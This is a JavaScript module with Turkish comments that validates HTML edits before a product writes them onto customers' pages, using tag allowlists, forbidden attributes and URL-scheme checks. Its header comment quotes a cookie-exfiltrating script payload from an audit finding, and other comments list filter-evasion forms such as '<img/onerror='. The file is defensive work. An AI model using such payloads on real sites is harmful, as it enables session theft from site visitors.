/**
 * DEĞİŞİKLİK İÇERİĞİ DENETİMİ: müşterinin sayfasına ne yazılabilir.
 *
 * ⚠️⚠️⚠️ BU DOSYA BİR GÜVENLİK KAPISI ve bir denetim bulgusundan doğdu
 *    (2026-09-06, ölçüldü). `POST /api/v1/kod-degisikligi/:tenantId` `tur`u
 *    çağırandan alıyordu ve `tur` yalnız KADEME ETİKETİNİ seçiyordu; içeriğin
 *    o türle ilgisi olup olmadığına HİÇBİR katman bakmıyordu. Ölçülen sonuç:
 *
 *      tur: 'ALT_METIN'  (kademe 0: onay yok, toplu uygulanabilir)
 *      sonrasi: '<img ...><script>fetch("https://.../"+document.cookie)</script>'
 *
 *    satır deftere giriyor, onaylanıyor, uygulanıyor, edge ucundan eklentiye
 *    servis ediliyor ve eklenti onu ziyaretçiye giden gövdeye basıyordu.
 *    Yani ürünün kendisi, müşterinin sayfasına kalıcı betik taşıyan bir yol
 *    açıyordu. Bu depo aynı sınıfı bir kez daha düzeltti (`escapeJsonLdForHtml`).
 *
 * ⚠️⚠️ DENETİM YAZMA YOLUNDA, UÇTA DEĞİL. `degisiklikYaz` tek giriş kapısı;
 *    kontrolü controller'a koymak, yarın eklenen ikinci bir üreticinin (kuyruk
 *    işi, iç servis) kapıyı atlaması demekti.
 *
 * ⚠️⚠️ AYRIŞTIRICIYLA DENETLENİYOR, DÜZENLİ İFADEYLE DEĞİL. `<scr\nipt`,
 *    `<SCRIPT/`, `<img/onerror=` gibi biçimler düzenli ifadeyi atlatır;
 *    tarayıcının gördüğü ağacı görmek için aynı ayrıştırıcı (parse5/cheerio)
 *    kullanılıyor. Zaten bu deponun tek HTML ayrıştırıcısı o.
 *
 * ⚠️ HEM `sonrasi` HEM `oncesi` DENETLENİYOR: geri alma `oncesi`yi sayfaya
 *    GERİ YAZIYOR, yani o da müşteriye giden bir dize.
 */

import * as cheerio from 'cheerio';
import { AppError } from '../../middleware/errorHandler.js';
import { TURLER } from './risk.js';

/**
 * Tür başına izinli etiketler.
 *
 * ⚠️⚠️ BEYAZ LİSTE, KARA LİSTE DEĞİL. Kara liste, yarın eklenen bir etiketi
 *    (ya da bugün akla gelmeyen birini) sessizce geçirirdi. Listede olmayan
 *    etiket reddediliyor ve bu, "unutmak" yönünde güvenli olan taraf.
 *
 * ⚠️ `SCRIPT_DEFER` `script` etiketini İÇERMEK ZORUNDA: işi zaten bir betiğe
 *    `defer` yazmak. Onu güvenli kılan şey etiket yasağı değil, KADEME 2 ve
 *    insan onayı; ayrıca aşağıdaki "yeni betik gövdesi yazılamaz" kuralı.
 */
export const IZINLI_ETIKETLER = Object.freeze({
  IC_BAGLANTI: Object.freeze(['a']),
  ALT_METIN: Object.freeze(['img']),
  PRECONNECT: Object.freeze(['link']),
  LCP_PRELOAD: Object.freeze(['link']),

  GORSEL_LAZY: Object.freeze(['img']),
  GORSEL_BOYUT: Object.freeze(['img']),
  /* ⚠️ `div`/`span` de listede çünkü `oncesi` ONLAR: bu tür anlamsız bir
     kapsayıcıyı anlamlı bir etiketle değiştiriyor ve denetim İKİ tarafı da
     görüyor (geri alma `oncesi`yi sayfaya geri yazıyor). */
  ANLAMLI_ETIKET: Object.freeze(['nav', 'main', 'header', 'footer', 'aside', 'section', 'article', 'figure', 'figcaption', 'div', 'span']),
  BASLIK_HIYERARSISI: Object.freeze(['h1', 'h2', 'h3', 'h4', 'h5', 'h6']),
  DIL_ETIKETI: Object.freeze(['html', 'body', 'div', 'span', 'p', 'section', 'article']),
  BOZUK_ISARETLEME: Object.freeze(['div', 'span', 'p', 'ul', 'ol', 'li', 'table', 'tbody', 'tr', 'td', 'th']),

  SCRIPT_DEFER: Object.freeze(['script']),
  OGE_TASIMA: Object.freeze(['div', 'span', 'p', 'section', 'article', 'aside', 'nav', 'link', 'img']),
});

/** Adres taşıyan öznitelikler; şeması ayrıca denetleniyor. */
const ADRES_OZNITELIKLERI = Object.freeze(['href', 'src', 'srcset', 'action', 'formaction', 'data', 'poster', 'xlink:href']);

/** İzinli adres şemaları. */
const IZINLI_SEMALAR = Object.freeze(['http:', 'https:', 'mailto:', 'tel:']);

/**
 * Hiçbir türde kabul edilmeyen öznitelikler.
 *
 * ⚠️⚠️ `on*` OLAY ÖZNİTELİKLERİ: `<img onerror=...>` bir betik etiketi
 *    olmadan betik çalıştırır ve etiket beyaz listesini tamamen atlar.
 * ⚠️ `srcdoc`, `style` ve `class` de yasak: `style` sayfayı görünmez
 *    kılabiliyor (ayrı bir denetim bulgusu), `class` müşterinin tema
 *    kurallarını değiştirebiliyor.
 */
/**
 * Sayfayı ya da içeriği GİZLEYEN öznitelikler.
 *
 * ⚠️⚠️ AYRI BİR DENETİM BULGUSU (09-06, ölçüldü). Kademe 0 bir öznitelik
 *    yazımı `<main hidden>` ya da `style="display:none"` ile sayfayı görünmez
 *    kılabiliyordu ve İKİ sağlık kapısı da (`belgeSagligi` ve `saglikOlc`)
 *    bunu `SAGLIKLI` görüyordu; ikisi de uzunluk ve iskelet ölçüyor, görünürlük
 *    ölçmüyor. `risk.js` kademe 0 için "yanlış olsa bile sayfa çalışmaya devam
 *    eder" diyor; gizleme o cümleyi yalanlıyor.
 * ⚠️ Bu öznitelikleri bizim hiçbir düzeltmemiz YAZMIYOR, yani yasak ürün
 *    yeteneğinden bir şey eksiltmiyor.
 */
const GIZLEYEN_OZNITELIKLER = Object.freeze(['hidden', 'inert', 'aria-hidden', 'style', 'class']);

export function yasakOznitelikMi(ad) {
  const a = String(ad || '').toLowerCase();
  return /^on/.test(a) || a === 'srcdoc' || GIZLEYEN_OZNITELIKLER.includes(a);
}

/** Adres güvenli mi (göreli adresler serbest). */
export function adresGuvenli(deger) {
  const d = String(deger || '').trim();
  if (!d) return true;
  /* Şemasız (göreli, kök göreli, protokol göreli) adres serbest. */
  if (!/^[a-z][a-z0-9+.-]*:/i.test(d)) return true;
  let sema;
  try {
    sema = new URL(d, 'https://ornek.gecerli').protocol;
  } catch {
    return false;
  }
  /* ⚠️⚠️ `data:` YALNIZ RASTER GÖRSEL. `data:text/html` tam bir belge taşır ve
     betik çalıştırır; `data:image/svg+xml` de öyle (SVG içinde `<script>`
     çalışır), o yüzden SVG de dışarıda. */
  if (sema === 'data:') return /^data:image\/(png|jpe?g|gif|webp|avif);/i.test(d);
  return IZINLI_SEMALAR.includes(sema);
}

/**
 * Bir HTML parçasını tür sözleşmesine göre denetler.
 *
 * @returns {{gecti:boolean, sebep:string|null, ayrinti:string|null}}
 */
export function parcaDenetle(parca, tur, { alan = 'sonrasi' } = {}) {
  const metin = parca == null ? '' : String(parca);
  if (!metin.trim()) return { gecti: true, sebep: null, ayrinti: null };

  const izinli = Object.hasOwn(IZINLI_ETIKETLER, tur) ? IZINLI_ETIKETLER[tur] : null;
  if (!izinli) return { gecti: false, sebep: 'BILINMEYEN_TUR', ayrinti: tur };

  let $;
  try {
    $ = cheerio.load(metin, null, false);
  } catch {
    return { gecti: false, sebep: 'AYRISTIRILAMADI', ayrinti: alan };
  }

  let hata = null;
  $('*').each((_, el) => {
    if (hata) return;
    const ad = String(el.tagName || '').toLowerCase();
    if (!izinli.includes(ad)) {
      hata = { sebep: 'IZINSIZ_ETIKET', ayrinti: `${alan}: <${ad}>` };
      return;
    }
    for (const [oz, deger] of Object.entries(el.attribs || {})) {
      if (yasakOznitelikMi(oz)) {
        hata = { sebep: 'YASAK_OZNITELIK', ayrinti: `${alan}: ${ad}[${oz}]` };
        return;
      }
      if (ADRES_OZNITELIKLERI.includes(oz.toLowerCase()) && !adresGuvenli(deger)) {
        hata = { sebep: 'GUVENSIZ_ADRES', ayrinti: `${alan}: ${ad}[${oz}]` };
        return;
      }
    }
  });
  if (hata) return { gecti: false, ...hata };

  /* ⚠️⚠️ BETİK GÖVDESİ YAZILAMAZ. `SCRIPT_DEFER` `<script>` etiketine izin
     veriyor çünkü işi ona `defer` yazmak; ama İÇİNE kod koymak apayrı bir
     fiil. Satır içi betik gövdesi taşıyan bir "erteleme" önerisi, erteleme
     değil kod enjeksiyonudur. */
  if (izinli.includes('script')) {
    let govdeli = false;
    $('script').each((_, el) => {
      if ($(el).text().trim()) govdeli = true;
    });
    if (govdeli) return { gecti: false, sebep: 'BETIK_GOVDESI', ayrinti: alan };
  }

  return { gecti: true, sebep: null, ayrinti: null };
}

/**
 * Bir değişikliğin iki metnini birden denetler ve geçmezse FIRLATIR.
 *
 * ⚠️ Fırlatıyor, sessizce temizlemiyor: gelen içerik sözleşmeye uymuyorsa
 *    onu "düzeltip" yazmak, çağıranın ne istediğini tahmin etmek olurdu ve
 *    sonuç kimsenin gözden geçirmediği bir metin olurdu.
 */
export function degisiklikIcerigiDenetle({ tur, oncesi, sonrasi }) {
  if (!Object.hasOwn(TURLER, String(tur))) {
    throw new AppError(`Tanınmayan değişiklik türü: ${tur}`, 400, { kod: 'BILINMEYEN_TUR' });
  }
  for (const [alan, deger] of [['sonrasi', sonrasi], ['oncesi', oncesi]]) {
    const r = parcaDenetle(deger, tur, { alan });
    if (!r.gecti) {
      throw new AppError(
        `Bu değişiklik "${tur}" türüne uymayan içerik taşıyor (${r.sebep}: ${r.ayrinti}). `
        + 'Müşterinin sayfasına yalnız türün izin verdiği işaretleme yazılabilir.',
        400,
        { kod: r.sebep, ayrinti: r.ayrinti },
      );
    }
  }
  return true;
}

export default { degisiklikIcerigiDenetle, parcaDenetle, adresGuvenli, yasakOznitelikMi, IZINLI_ETIKETLER };
